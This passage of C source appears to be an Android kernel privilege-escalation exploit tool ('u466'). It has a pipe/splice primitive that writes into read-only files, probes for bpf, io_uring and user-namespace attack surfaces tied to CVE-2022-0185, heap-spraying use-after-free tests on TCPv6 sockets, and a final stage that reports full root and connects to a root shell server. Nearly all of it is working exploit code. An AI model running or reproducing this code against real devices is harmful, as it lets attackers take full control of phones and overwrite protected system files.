		 *     the rest of that page (the anchor page) — callers keep
		 *     payloads <=4095 bytes starting at offset 1.
		 */
		const char *tgt = argv[2], *src = argv[3];
		long off = strtol(argv[4], NULL, 0);
		int sfd, tfd, p[2], done = 0;
		struct stat st;
		char *data;
		ssize_t n;
		long pos, rem;

		sfd = open(src, O_RDONLY);
		if (sfd < 0) {
			perror("dpipe:src");
			return 1;
		}
		if (fstat(sfd, &st) || st.st_size <= 0 ||
		    st.st_size > (1 << 20)) {
			fprintf(stderr, "dpipe: bad src size\n");
			close(sfd);
			return 1;
		}
		data = malloc((size_t)st.st_size);
		if (!data)
			return 1;
		n = read(sfd, data, (size_t)st.st_size);
		close(sfd);
		if (n != st.st_size) {
			fprintf(stderr, "dpipe: short read\n");
			return 1;
		}
		tfd = open(tgt, O_RDONLY);
		if (tfd < 0) {
			perror("dpipe:tgt");
			return 1;
		}
		if (pipe(p) != 0) {
			perror("dpipe:pipe");
			return 1;
		}
		/* fill must not block when the pipe is full */
		(void)fcntl(p[1], F_SETFL, O_NONBLOCK);
		{
			char page[4096];
			int filled = 0, drained = 0;

			memset(page, 'A', sizeof(page));
			while (filled < 65536) {
				int w = (int)write(p[1], page, sizeof(page));

				if (w <= 0)
					break;
				filled += w;
			}
			while (drained < filled) {
				int rr = (int)read(p[0], page, sizeof(page));

				if (rr <= 0)
					break;
				drained += rr;
			}
		}
		pos = off;
		rem = n;
		while (rem > 0) {
			long avail, chunk;
			loff_t so;
			ssize_t sp, w;

			if (pos <= 0 || (pos & 4095) == 0) {
				fprintf(stderr,
					"dpipe: page-boundary byte at %ld not writable\n",
					pos);
				break;
			}
			avail = 4096 - (pos & 4095);
			if (avail > 4095)
				avail = 4095;	/* never write a full page in
						 * one shot — the kTLS sk_msg
						 * wrap fails on4096-byte
						 * chunks (observed) */
			chunk = rem < avail ? rem : avail;
			so = pos - 1;
			sp = splice(tfd, &so, p[1], NULL, 1, 0);
			if (sp != 1) {
				perror("dpipe:splice");
				break;
			}
			w = write(p[1], data + (n - rem), (size_t)chunk);
			if (w != chunk) {
				perror("dpipe:write");
				break;
			}
			pos += w;
			rem -= w;
			done += (int)w;
		}
		fprintf(stderr, "dpipe: wrote %d/%zd bytes at %ld into %s\n",
			done, n, off, tgt);
		close(tfd);
		close(p[0]);
		close(p[1]);
		return done == (int)n ? 0 : 1;
	}
	if (argc > 1 && strcmp(argv[1], "dread") == 0 && argc == 5) {
		const char *tgt = argv[2];
		long off = strtol(argv[3], NULL, 0);
		int len = (int)strtol(argv[4], NULL, 0);
		int fd = open(tgt, O_RDONLY);
		char buf[512];
		ssize_t got;
		long i;

		if (fd < 0) {
			perror("dread");
			return 1;
		}
		if (len > (int)sizeof(buf))
			len = (int)sizeof(buf);
		got = pread(fd, buf, (size_t)len, off);
		close(fd);
		if (got < 0) {
			perror("dread:pread");
			return 1;
		}
		fprintf(stderr, "dread %s @%ld (%zd bytes):\n", tgt, off, got);
		for (i = 0; i < got; i++)
			fprintf(stderr, "%02x%s", (unsigned char)buf[i],
				((i + 1) % 32) ? " " : "\n");
		fprintf(stderr, "\n");
		return 0;
	}
	if (argc > 1 && strcmp(argv[1], "probe") == 0) {
		/*
		 * Door probes: which kernel interfaces can an unprivileged
		 * shell actually use on THIS device?
		 *   bpf(280) BPF_PROG_LOAD with garbage -> EPERM = disabled,
		 *     anything else = unprivileged bpf POSSIBLE (eBPF CVEs).
		 *   io_uring_setup(425) -> works = io_uring CVEs possible.
		 */
		union {
			char raw[256];
			struct { /* minimal bpf attr */ uint32_t a[8]; } b;
		} attr;
		int r;

		memset(&attr, 0, sizeof(attr));
		errno = 0;
		r = (int)syscall(280, 5, &attr, 32); /* BPF_PROG_LOAD */
		fprintf(stderr, "[u466] bpf(PROG_LOAD): r=%d %s\n", r,
			r == 0 ? "?? unexpected-ok" : strerror(errno));
		{
			struct {
				uint32_t sq_entries;
				uint32_t cq_entries;
				uint32_t flags;
				uint32_t sq_thread_cpu;
				uint32_t sq_thread_idle;
				uint32_t features;
				uint32_t wq_fd;
				uint32_t resv[3];
				uint64_t sq_off[8];
				uint64_t cq_off[8];
			} p;

			memset(&p, 0, sizeof(p));
			errno = 0;
			r = (int)syscall(425, 8, &p); /* io_uring_setup */
			fprintf(stderr, "[u466] io_uring_setup: r=%d %s\n", r,
				r >= 0 ? "USABLE" : strerror(errno));
			if (r >= 0)
				close(r);
		}
		return 0;
	}
	if (argc > 1 && strcmp(argv[1], "fstest5") == 0) {
		/*
		 * Discriminating tests after unshare(CLONE_NEWUSER) (full
		 * caps in the new userns, SID unchanged):
		 *  (a) mount(tmpfs) directly -> if OK, SELinux allows
		 *      sys_admin for shell and the NEWNS failure isElse;
		 *      if EPERM -> SELinux capability wall (dontaudit'd),
		 *      killing fsopen/CVE-2022-0185 and all ns exploits.
		 *  (b) unshare(CLONE_NEWNET) -> same gate as NEWNS.
		 *  (c) unprivileged bpf sysctl -> eBPF CVE door.
		 */
		char line[64];
		int r, fd;
		ssize_t n;

		if (syscall(SYS_unshare, CLONE_NEWUSER) != 0) {
			fprintf(stderr, "[u466] unshare(USER) failed: %s\n",
				strerror(errno));
			return 1;
		}
		(void)mkdir("/data/local/tmp/mt5", 0777);
		errno = 0;
		r = (int)syscall(SYS_mount, "none", "/data/local/tmp/mt5",
				 "tmpfs", 0UL, "");
		fprintf(stderr, "[u466] mount(tmpfs): %s\n",
			r == 0 ? "OK — sys_admin ALLOWED" : strerror(errno));
		if (r == 0)
			(void)syscall(SYS_umount2, "/data/local/tmp/mt5", 0);
		errno = 0;
		r = (int)syscall(SYS_unshare, CLONE_NEWNET);
		fprintf(stderr, "[u466] unshare(NET): %s\n",
			r == 0 ? "OK" : strerror(errno));
		fd = open("/proc/sys/kernel/unprivileged_bpf_disabled",
			  O_RDONLY | O_CLOEXEC);
		if (fd >= 0) {
			n = read(fd, line, sizeof(line) - 1);
			close(fd);
			if (n > 0) {
				line[n] = 0;
				fprintf(stderr,
					"[u466] unprivileged_bpf_disabled=%s",
					line);
			}
		} else {
			fprintf(stderr, "[u466] bpf sysctl: %s\n",
				strerror(errno));
		}
		return 0;
	}
	if (argc > 1 && strcmp(argv[1], "fstest4") == 0) {
		/*
		 * The working sequence (toybox -Um proves it exists):
		 * unshare(CLONE_NEWUSER)  -> commits new cred with FULL caps
		 * unshare(CLONE_NEWNS)   -> now ns_capable sees the full caps
		 * fsopen/fsconfig        -> CVE-2022-0185 surface
		 */
		static const char *fstypes[] = {
			"ext4", "ecryptfs", "ufs", "exfat", "vfat", "cifs",
			"f2fs", "overlay", "ext2", NULL
		};
		char line[256];
		FILE *f;
		int r, i;

		errno = 0;
		r = (int)syscall(SYS_unshare, CLONE_NEWUSER);
		fprintf(stderr, "[u466] unshare(USER): %s\n",
			r == 0 ? "OK" : strerror(errno));
		if (r != 0)
			return 1;
		f = fopen("/proc/self/status", "r");
		if (f) {
			while (fgets(line, sizeof(line), f))
				if (!strncmp(line, "CapEff", 6))
					fprintf(stderr, "[u466] %s", line);
			fclose(f);
		}
		errno = 0;
		r = (int)syscall(SYS_unshare, CLONE_NEWNS);
		fprintf(stderr, "[u466] unshare(NS): %s\n",
			r == 0 ? "OK" : strerror(errno));
		if (r != 0)
			return 1;
		for (i = 0; fstypes[i]; i++) {
			int fd = (int)syscall(430, fstypes[i], 0);

			if (fd < 0) {
				fprintf(stderr, "[u466] fsopen(%s): %s\n",
					fstypes[i], strerror(errno));
				continue;
			}
			errno = 0;
			r = (int)syscall(431, fd, 1, "x", "y", 0);
			fprintf(stderr, "[u466] fsopen(%s)=OK SET_STRING=%d (%s)\n",
				fstypes[i], r,
				r == 0 ? "LEGACY-PATH" : strerror(errno));
			close(fd);
		}
		return 0;
	}
	if (argc > 1 && strcmp(argv[1], "fstest3") == 0) {
		/*
		 * Staged unshare diagnosis: each variant runs in its own
		 * forked child so a successful unshare cannot pollute the
		 * next test.  Compare ns/user inodes to the parent's.
		 */
		static const unsigned long variants[] = {
			CLONE_NEWUSER, CLONE_NEWNS, CLONE_NEWUSER | CLONE_NEWNS
		};
		static const char *names[] = { "USER", "NS", "USER|NS" };
		char parent_ns[128];
		ssize_t pl;
		int v, i;

		pl = readlink("/proc/self/ns/user", parent_ns,
			      sizeof(parent_ns) - 1);
		if (pl > 0)
			parent_ns[pl] = 0;
		else
			strcpy(parent_ns, "?");
		fprintf(stderr, "[u466] parent ns/user=%s\n", parent_ns);

		for (v = 0; v < 3; v++) {
			pid_t p = fork();

			if (p == 0) {
				char child_ns[128];
				ssize_t cl;
				int r;

				errno = 0;
				r = (int)syscall(SYS_unshare, variants[v]);
				fprintf(stderr, "[u466] unshare(%s): r=%d %s\n",
					names[v], r,
					r == 0 ? "OK" : strerror(errno));
				cl = readlink("/proc/self/ns/user", child_ns,
					      sizeof(child_ns) - 1);
				if (cl > 0) {
					child_ns[cl] = 0;
					fprintf(stderr,
						"[u466]   child ns/user=%s (%s)\n",
						child_ns,
						strcmp(child_ns, parent_ns) ?
						"NEW" : "same-as-parent");
				}
				_exit(0);
			}
			waitpid(p, NULL, 0);
		}
		/* also: caps right after an in-child USER unshare, no exec */
		{
			pid_t p = fork();

			if (p == 0) {
				char line[256];
				FILE *f;

				if (syscall(SYS_unshare, CLONE_NEWUSER) != 0) {
					fprintf(stderr, "[u466] u2 fail %s\n",
						strerror(errno));
					_exit(1);
				}
				f = fopen("/proc/self/status", "r");
				if (f) {
					while (fgets(line, sizeof(line), f))
						if (!strncmp(line, "Cap", 3))
							fprintf(stderr,
								"[u466] caps-after-unshare: %s",
								line);
					fclose(f);
				}
				_exit(0);
			}
			waitpid(p, NULL, 0);
		}
		(void)i;
		return 0;
	}
	if (argc > 1 && strcmp(argv[1], "fstest2") == 0) {
		/*
		 * In-process userns test (NO exec between unshare and
		 * fsopen — exec is what dropped the caps in the earlier
		 * unshare -Urm sh -c test): unshare(CLONE_NEWUSER|CLONE_NEWNS)
		 * in this very process, then retry fsopen.
		 */
		char buf[256];
		int fd, r, i;
		static const char *fstypes[] = {
			"ext4", "ecryptfs", "ufs", "exfat", "vfat", "cifs",
			"f2fs", "overlay", NULL
		};
		FILE *f = fopen("/proc/self/status", "r");

		if (f) {
			while (fgets(buf, sizeof(buf), f))
				if (!strncmp(buf, "Cap", 3) ||
				    !strncmp(buf, "Uid", 3))
					fprintf(stderr, "[u466] pre: %s", buf);
			fclose(f);
		}
		r = (int)syscall(SYS_unshare, CLONE_NEWUSER | CLONE_NEWNS);
		/* unshare: arm64 __NR_unshare = 272 */
		if (r != 0) {
			fprintf(stderr, "[u466] unshare(USER|NS): %s\n",
				strerror(errno));
			return 1;
		}
		fprintf(stderr, "[u466] unshare(USER|NS) ok\n");
		f = fopen("/proc/self/status", "r");
		if (f) {
			while (fgets(buf, sizeof(buf), f))
				if (!strncmp(buf, "Cap", 3))
					fprintf(stderr, "[u466] post: %s", buf);
			fclose(f);
		}
		for (i = 0; fstypes[i]; i++) {
			fd = (int)syscall(430, fstypes[i], 0);
			if (fd < 0) {
				fprintf(stderr, "[u466] fsopen(%s): %s\n",
					fstypes[i], strerror(errno));
				continue;
			}
			errno = 0;
			r = (int)syscall(431, fd, 1, "x", "y", 0);
			fprintf(stderr, "[u466] fsopen(%s)=OK SET_STRING=%d (%s)\n",
				fstypes[i], r,
				r == 0 ? "LEGACY-OK" : strerror(errno));
			close(fd);
		}
		return 0;
	}
	if (argc > 1 && strcmp(argv[1], "fstest") == 0) {
		/*
		 * CVE-2022-0185 surface probe: which registered filesystems
		 * use the legacy fs_context (legacy_parse_param — the buggy
		 * one)?  Safe: ONE small SET_STRING each; the overflow needs
		 * the big-buffer sequence which we only run later, on one
		 * confirmed-legacy fs, with care.
		 *   legacy path  -> SET_STRING returns 0
		 *   native fsctx -> parser rejects unknown key (EINVAL etc.)
		 */
		static const char *fstypes[] = {
			"ext4", "ext3", "ext2", "f2fs", "vfat", "msdos",
			"exfat", "ecryptfs", "ufs", "cifs", "smb3", "overlay",
			"erofs", "incremental-fs", "hmdfs", "fuse", "squashfs",
			NULL
		};
		int i;

		for (i = 0; fstypes[i]; i++) {
			int fd = (int)syscall(430, fstypes[i], 0); /* fsopen */
			int r, err;

			if (fd < 0) {
				fprintf(stderr, "[u466] fsopen(%s): %s\n",
					fstypes[i], strerror(errno));
				continue;
			}
			errno = 0;
			r = (int)syscall(431, fd, 1, "x", "y", 0); /* SET_STRING */
			err = errno;
			fprintf(stderr, "[u466] fsopen(%s)=fd%d SET_STRING ret=%d (%s)\n",
				fstypes[i], fd, r,
				r == 0 ? "LEGACY-OK" : strerror(err));
			close(fd);
		}
		return 0;
	}
	if (argc > 1 && strcmp(argv[1], "trigtest7") == 0) {
		/*
		 * Decisive write-visibility test (single parents can never
		 * work: their slab stays mixed with stale objects and never
		 * empties, so its page never reaches the allocator).
		 *   1. fill every partial TCPv6 slab (spray, held open)
		 *   2. create24 triggers -> fresh, all-ours slabs
		 *   3. close all parents -> those slabs empty -> pages out
		 *      (poll slab num for the drop)
		 *   4. claim pages with a 0x41-patterned mapping
		 *   5. close all children (linger0 -> destructor runs inside
		 *      close ->16-byte NULL write into parent+2816)
		 *   6. poll the pattern for zero runs (the write), up to30s
		 */
		int parents[256], children[256], spray[600];
		int n = 0, i, t, ns = 0, pre, post = -1, post_create = -1;
		size_t sz = 64UL * 1024UL * 1024UL;
		unsigned char *m;
		int hits = 0, shown = 0;
		int first_hit_ms = -1;

		for (i = 0; i < 600; i++) {
			int s = socket(AF_INET6, SOCK_STREAM | SOCK_CLOEXEC, 0);

			if (s < 0)
				break;
			spray[ns++] = s;
		}
		pre = cc_tcp6_num();
		fprintf(stderr, "[u466] t7 spray=%d tcp6 num pre=%d\n", ns, pre);
		for (i = 0; i < 200 && n < 256; i++) {
			int p = -1, c = -1;

			if (cc_make_trigger((uint16_t)(21900 + i), &p, &c))
				break;
			parents[n] = p;
			children[n] = c;
			n++;
		}
		post_create = cc_tcp6_num();
		fprintf(stderr, "[u466] t7 triggers=%d num pre=%d post_create=%d\n",
			n, pre, post_create);
		for (i = 0; i < n; i++)
			close(parents[i]);
		/* need >min_partial(~11) all-ours slabs emptied before slub
		 * returns any of them to the page allocator */
		for (t = 0; t < 150; t++) {
			post = cc_tcp6_num();
			if (post >= 0 && post_create > 0 && post < post_create)
				break;
			cc_sleep_us(100000);
		}
		fprintf(stderr,
			"[u466] t7 after parent close: num %d -> %d (%s)\n",
			post_create, post,
			post < post_create ? "SLABS RELEASED" : "no drop");
		cc_sleep_us(500000);
		m = mmap(NULL, sz, PROT_READ | PROT_WRITE,
			 MAP_PRIVATE | MAP_ANONYMOUS | MAP_POPULATE, -1, 0);
		if (m == MAP_FAILED) {
			fprintf(stderr, "[u466] t7 mmap FAILED\n");
			return 1;
		}
		memset(m, 0x41, sz);
		fprintf(stderr, "[u466] t7 pattern claimed, closing %d children\n", n);
		for (i = 0; i < n; i++)
			close(children[i]);
		/* poll for the write: destructor should be immediate (linger0),
		 * but allow up to30s in case something still defers it */
		for (t = 0; t < 150; t++) {
			size_t off;

			hits = 0;
			shown = 0;
			for (off = 0; off + 16 <= sz; off += 8) {
				size_t k;

				for (k = 0; k < 16; k++)
					if (m[off + k] != 0)
						break;
				if (k == 16) {
					if (shown < 8) {
						fprintf(stderr,
							"[u466] t7 WRITE HIT at +%lu bytes (MiB=%lu)\n",
							(unsigned long)off,
							(unsigned long)(off >> 20));
						shown++;
					}
					hits++;
					off += 8;
				}
			}
			if (hits) {
				first_hit_ms = (t + 1) * 200;
				break;
			}
			cc_sleep_us(200000);
		}
		fprintf(stderr,
			"[u466] t7 RESULT: hits=%d first_hit_within=%dms (0 = write never fired in30s)\n",
			hits, first_hit_ms);
		munmap(m, sz);
		for (i = 0; i < ns; i++)
			close(spray[i]);
		return hits ? 0 : 2;
	}
	if (argc > 1 && strcmp(argv[1], "trigtest6") == 0) {
		/*
		 * Where do the trigger's sockets actually live?  Print both
		 * TCP and TCPv6 cache counts plus the port's table entry
		 * while the parent/child are still open, then after close.
		 */
		int p1 = -1, p2 = -1;

		if (cc_make_trigger(21810, &p1, &p2)) {
			fprintf(stderr, "[u466] t6 create FAILED\n");
			return 1;
		}
		fprintf(stderr, "[u466] t6 OPEN: fd p1=%d p2=%d\n", p1, p2);
		cc_slab_line("TCPv6 ");
		cc_slab_line("TCP ");
		cc_port_line("/proc/net/tcp", "5532");
		cc_port_line("/proc/net/tcp6", "5532");
		close(p1);
		close(p2);
		cc_sleep_us(1500000);
		fprintf(stderr, "[u466] t6 CLOSED:\n");
		cc_slab_line("TCPv6 ");
		cc_slab_line("TCP ");
		cc_port_line("/proc/net/tcp", "5532");
		cc_port_line("/proc/net/tcp6", "5532");
		return 0;
	}
	if (argc > 1 && strcmp(argv[1], "trigtest5") == 0) {
		/*
		 * A/B free-timing test:
		 *   A: close parent+child immediately  (trigtest: freed,60x)
		 *   B: close parent, wait, then child  (trigtest4: never freed)
		 * with tcp6 counts at each step to see exactly when (or if)
		 * the converted parent's object returns to the slab.
		 */
		int p1 = -1, p2 = -1, q1 = -1, q2 = -1;
		int c0, c1, c2, c3, c4;

		c0 = cc_tcp6_active();
		if (cc_make_trigger(21800, &p1, &p2)) {
			fprintf(stderr, "[u466] t5A create FAILED\n");
			return 1;
		}
		c1 = cc_tcp6_active();
		close(p1);
		close(p2);
		cc_sleep_us(2000000);
		c2 = cc_tcp6_active();
		fprintf(stderr,
			"[u466] t5A (immediate close): %d -> create %d -> closed+2s %d\n",
			c0, c1, c2);

		if (cc_make_trigger(21801, &q1, &q2)) {
			fprintf(stderr, "[u466] t5B create FAILED\n");
			return 1;
		}
		close(q1);
		cc_sleep_us(1500000);
		c3 = cc_tcp6_active();
		close(q2);
		cc_sleep_us(2000000);
		c4 = cc_tcp6_active();
		fprintf(stderr,
			"[u466] t5B (delayed child): parent-closed+1.5s %d -> child-closed+2s %d\n",
			c3, c4);
		return 0;
	}
	if (argc > 1 && strcmp(argv[1], "trigtest4") == 0) {
		/*
		 * Self-contained write-visibility test:
		 *  1. create trigger, record slab state
		 *  2. close parent only (frees parent tcp6 object)
		 *  3. claim pages with a 0x41-patterned mapping
		 *  4. close child2 -> its destructor must NULL 16 bytes at
		 *     parent+2816, which — if our mapping got that page —
		 *     shows up as a zero run in the pattern
		 */
		int p1 = -1, p2 = -1;
		size_t sz = 64U * 1024U * 1024U;
		unsigned char *m;
		size_t off, hits = 0, shown = 0;
		int before, after;

		if (cc_make_trigger(21700, &p1, &p2)) {
			fprintf(stderr, "[u466] trigtest4 create FAILED\n");
			return 1;
		}
		before = cc_tcp6_active();
		close(p1);
		cc_sleep_us(1500000);
		fprintf(stderr, "[u466] t4 parent closed: tcp6 %d -> %d\n",
			before, cc_tcp6_active());
		m = mmap(NULL, sz, PROT_READ | PROT_WRITE,
			 MAP_PRIVATE | MAP_ANONYMOUS | MAP_POPULATE, -1, 0);
		if (m == MAP_FAILED) {
			fprintf(stderr, "[u466] t4 mmap FAILED\n");
			close(p2);
			return 1;
		}
		memset(m, 0x41, sz);
		fprintf(stderr, "[u466] t4 claim mapped, closing child\n");
		close(p2);
		cc_sleep_us(1500000);
		for (off = 0; off + 16 <= sz; off += 8) {
			size_t k;

			for (k = 0; k < 16; k++)
				if (m[off + k] != 0)
					break;
			if (k == 16) {
				if (shown < 8) {
					fprintf(stderr,
						"[u466] t4 WRITE HIT at MiB=%lu\n",
						(unsigned long)(off >> 20));
					shown++;
				}
				hits++;
				off += 8;
			}
		}
		fprintf(stderr, "[u466] t4 total write-hits=%lu\n",
			(unsigned long)hits);
		after = cc_tcp6_active();
		fprintf(stderr, "[u466] t4 after: tcp6 active=%d\n", after);
		munmap(m, sz);
		return 0;
	}
	if (argc > 1 && strcmp(argv[1], "trigtest2") == 0) {
		/* isolate parent-free latency: close parent first (as the
		 * attempt does), observe, then close child2 */
		int p1 = -1, p2 = -1;

		if (cc_make_trigger(21600, &p1, &p2)) {
			fprintf(stderr, "[u466] trigtest2 create FAILED\n");
			return 1;
		}
		close(p1);
		cc_sleep_us(1000000);
		fprintf(stderr, "[u466] after-parent-close ");
		cc_slab_line("TCPv6");
		close(p2);
		cc_sleep_us(1000000);
		fprintf(stderr, "[u466] after-child-close ");
		cc_slab_line("TCPv6");
		fprintf(stderr, "[u466] trigtest2 done\n");
		return 0;
	}
	if (argc > 1 && strcmp(argv[1], "trigtest") == 0) {
		int p1 = -1, p2 = -1;

		if (cc_make_trigger(21500, &p1, &p2)) {
			fprintf(stderr, "[u466] trigtest FAILED\n");
			return 1;
		}
		fprintf(stderr, "[u466] trigtest OK (parent=%d child=%d)\n",
			p1, p2);
		close(p1);
		close(p2);
		return 0;
	}
	if (argc > 1 && strcmp(argv[1], "rootserver") == 0)
		return cc_run_rootserver();
	if (argc > 1 && strcmp(argv[1], "connect") == 0)
		return cc_connect_relay() == 0 ? 0 : 1;

	/* safety: unknown/absent mode must NOT run the legacy exploit */
	fprintf(stderr,
		"usage: u466 <ktlstest | dwrap TGT SRC OFF | dpipe TGT SRC OFF"
		" | dread TGT OFF LEN | sockprobe | trigtest* | socktest*"
		" | fstest* | probe | rootserver | connect>\n");
	return 1;

	/* shared with all forked victim children */
	g_shared = mmap(NULL, sizeof(*g_shared), PROT_READ | PROT_WRITE,
			MAP_SHARED | MAP_ANONYMOUS, -1, 0);
	if (g_shared == MAP_FAILED) {
		fprintf(stderr, "[u466] shared state mmap failed\n");
		return 1;
	}
	memset(g_shared, 0, sizeof(*g_shared));

	if (getuid() == 0)
		cc_become_root_shell();
	if (readlink("/proc/self/exe", g_self_path,
		     sizeof(g_self_path) - 1) <= 0)
		return 1;
	for (attempt = 0; attempt < CC_MAX_ATTEMPTS; attempt++) {
		fprintf(stderr, "[u466] attempt %d/%d\n", attempt + 1,
			CC_MAX_ATTEMPTS);
		if (cc_run_attempt(&cc_attempts[attempt]) == 0)
			break;
	}
	if (!atomic_load(&g_shared->winner_pid))
		return 2;
	{
		int state = atomic_load(&g_shared->finish_state);

		if (state == 1) {
			fprintf(stderr,
				"[u466] FULL ROOT - server is up\n"
				"  marker : %s\n"
				"  shell  : run  /data/local/tmp/u466 connect\n",
				CC_MARKER_PATH);
			return cc_connect_relay() == 0 ? 0 : 4;
		}
		if (state == 0) {
			fprintf(stderr,
				"[u466] winner found but finish timed out\n");
			return 3;
		}
	}
	/* state == 2: winner exec'd a uid0 shell (this process was replaced) */
	return 5;
}
